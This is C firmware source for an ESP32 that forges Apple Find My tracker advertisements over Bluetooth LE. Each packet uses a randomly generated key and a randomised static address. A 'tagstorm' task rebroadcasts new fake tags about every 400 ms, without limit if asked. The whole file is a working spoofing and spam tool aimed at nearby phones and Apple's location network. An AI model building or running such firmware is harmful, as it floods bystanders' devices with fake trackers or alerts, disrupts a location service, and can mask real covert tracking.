#include "findmy.h"
#include "ble_spam.h"
#include "esp_gap_ble_api.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "spyscan_out.h"
#include <string.h>

static uint8_t s_findmy_pubkey[28];

bool findmy_keygen(void) {
  esp_fill_random(s_findmy_pubkey, sizeof(s_findmy_pubkey));
  return true;
}

/* 35 bytes exact: 1E FF 4C 00 12 19 00 + 28 key bytes. */
static size_t findmy_payload(uint8_t *out) {
  uint8_t *p = out;
  *p++ = 0x1E;
  *p++ = 0xFF;
  *p++ = 0x4C;
  *p++ = 0x00;
  *p++ = 0x12;
  *p++ = 0x19;
  *p++ = 0x00; /* 0x01 = separated */
  memcpy(p, s_findmy_pubkey, 28);
  p += 28;
  return (size_t)(p - out);
}

void findmy_broadcast(uint8_t rounds) {
  if (!ble_up() || !findmy_keygen()) {
    sc_out("X,0,findmy,0,keygen_fail\n");
    return;
  }

  esp_ble_gap_ext_adv_params_t par = {
      .type = ESP_BLE_GAP_SET_EXT_ADV_PROP_NONCONN_NONSCANNABLE_UNDIRECTED,
      .interval_min = 0x0020,
      .interval_max = 0x0020,
      .channel_map = ADV_CHNL_ALL,
      .own_addr_type = BLE_ADDR_TYPE_RANDOM,
      .filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
      .primary_phy = ESP_BLE_GAP_PHY_1M,
      .secondary_phy = ESP_BLE_GAP_PHY_1M,
      .sid = 0,
      .scan_req_notif = false,
  };
  uint8_t inst = 0;
  esp_ble_gap_ext_adv_stop(1, &inst);
  vTaskDelay(pdMS_TO_TICKS(20));
  esp_ble_gap_ext_adv_set_params(inst, &par);
  esp_bd_addr_t a;
  esp_fill_random(a, sizeof(a));
  a[0] |= 0xC0; /* static random address */
  esp_ble_gap_ext_adv_set_rand_addr(inst, a);

  uint8_t pl[40];
  size_t n = findmy_payload(pl);
  esp_ble_gap_config_ext_adv_data_raw(inst, (uint32_t)n, pl);
  vTaskDelay(pdMS_TO_TICKS(80));

  esp_ble_gap_ext_adv_t ext_adv = {
      .instance = inst,
      .duration = 0,
      .max_events = 0,
  };
  esp_err_t ae = esp_ble_gap_ext_adv_start(1, &ext_adv);
  sc_tx_log("findmy", (int)ae);

  sc_out("X,%lu,findmy,%u,live\n", (unsigned long)(esp_timer_get_time() / 1000),
         rounds);
}

static volatile bool s_tagstorm_on = false;

void findmy_stop(void) {
  s_tagstorm_on = false;
  uint8_t inst = 0;
  esp_ble_gap_ext_adv_stop(1, &inst);
}

static void tagstorm_task(void *arg) {
  uint16_t cycles = (uint16_t)(uintptr_t)arg;
  uint16_t done = 0;
  for (uint16_t c = 0; (cycles == 0 || c < cycles) && s_tagstorm_on; c++) {
    findmy_broadcast(1);
    done++;
    sc_out("X,%lu,tagstorm,%u,%02x%02x%02x%02x\n",
           (unsigned long)(esp_timer_get_time() / 1000), (unsigned)done,
           s_findmy_pubkey[0], s_findmy_pubkey[1], s_findmy_pubkey[2],
           s_findmy_pubkey[3]);
    vTaskDelay(pdMS_TO_TICKS(300)); /* ~400 ms total cycle incl. broadcast */
  }
  findmy_stop();
  s_tagstorm_on = false;
  sc_out("X,%lu,tagstorm,done,%u\n",
         (unsigned long)(esp_timer_get_time() / 1000), (unsigned)done);
  vTaskDelete(NULL);
}

void findmy_tagstorm(uint16_t cycles) {
  /* cycles == 0 means run continuously until findmy_stop() */
  if (s_tagstorm_on) {
    s_tagstorm_on = false;
    vTaskDelay(pdMS_TO_TICKS(50));
  }
  s_tagstorm_on = true;
  xTaskCreate(tagstorm_task, "tagstorm", 3072, (void *)(uintptr_t)cycles, 3,
              NULL);
}
